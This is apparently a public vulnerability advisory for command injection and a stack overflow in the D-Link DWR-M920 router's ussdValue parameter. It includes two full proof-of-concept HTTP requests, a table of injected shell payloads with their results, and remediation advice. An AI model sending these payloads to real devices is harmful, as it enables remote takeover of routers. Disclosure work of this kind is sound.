# vendor: D-Link

product: DWR-M920

version: v1.1.5、V1.1.7

type: Command Injection


# Vulnerability Description

A vulnerability has been found in D-Link DWR-M920 V1.1.50、V1.1.70. This vulnerability can be triggered through the route **/boafrm/formUSSDSetup**. The manipulation of the argument **ussdValue** leads to command injection and Stack Buffer Overflow. The attack is possible to be carried out remotely. The exploit has been disclosed to the public and may be used.


# Vulnerability Details

v1.1.50:

The **sub_41CF20** function retrieves the **ussdValue** parameter from the user request. The parameter is passed to the sprintf function without any sanitization and length check, and the result is passed to the system function via sub_41CDBC, which may cause command injection and Stack Buffer Overflow.

<img width="1015" height="482" alt="image-20260518232643287" src="https://github.com/user-attachments/assets/e6f603fa-d768-49bc-9c6a-99c6aa0ad8a4" />




The `ussdValue` is placed inside double quotes within single quotes: `'AT+CUSD=1,"%s",15'`. Breaking out requires closing the single quote with `'`, then injecting a shell command, then commenting the remainder with `#`.

v1.1.70:

The **sub_41CF20** function (same address) has identical code structure. The ussdValue parameter flows through the same sprintf→system chain without sanitization.


# Reproduction

First, visit `http://192.168.145.157:8080/ussd.htm` ，send the `poc` to execute the command.


poc1:

command injection

```
POST /boafrm/formUSSDSetup HTTP/1.1
Host: 192.168.145.157:8080
Content-Length: 93
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://192.168.145.157:8080
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.127 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.145.157:8080/ussd.htm
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: webuicookie=lVRvMt21ob82WHLJMEx0SFTi
Connection: close

ussdStatusInput=ussd&ussdValue='; cat /proc/version > /tmp/ussd_pwn #&submit-url=/ussd.htm
```

<img width="681" height="122" alt="image-20260518232403725" src="https://github.com/user-attachments/assets/5780890a-b2dd-4ad0-9cbb-b7bf45d34f04" />




poc2:

stack buffer overflow

```
POST /boafrm/formUSSDSetup HTTP/1.1
Host: 192.168.145.157:8080
Content-Length: 93
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://192.168.145.157:8080
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.127 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.145.157:8080/ussd.htm
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: webuicookie=lVRvMt21ob82WHLJMEx0SFTi
Connection: close

ussdStatusInput=ussd&ussdValue=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```



# Verification

| Test                                            | Response Time | Result                  |
| ----------------------------------------------- | :-----------: | ----------------------- |
| Normal (`*100#`)                                |     0.17s     | Baseline                |
| Sleep injection (`'; sleep 5 #`)                |   **5.24s**   | Command executed        |
| File creation (`'; echo PWNED > /tmp/x #`)      |     0.17s     | File created, verified  |
| Kernel read (`'; cat /proc/version > /tmp/v #`) |     0.17s     | `Linux version 4.1.17+` |



# fix

- **Command Injection:**

  - Do not pass untrusted input directly to `system()`. Instead, validate and sanitize:
    - Allow only USSD-legal characters: digits, `*`, `#`, `+`.
    - Reject any input containing shell metacharacters (`;`, `|`, `&`, `$`, `` ` ``, `'`, `"`, `(`, `)`, `<`, `>`, etc.).

  **Stack Buffer Overflow:**

  - Use `snprintf(v23, sizeof(v23), ...)` instead of `sprintf(v23, ...)` — truncates at buffer boundary.
  - Alternatively, validate `ussdValue` length before formatting — reject input exceeding 40 characters.
  - If possible, avoid `system()` entirely and use a safer API (e.g., `execve` with explicit arguments, or a dedicated library function for AT commands).
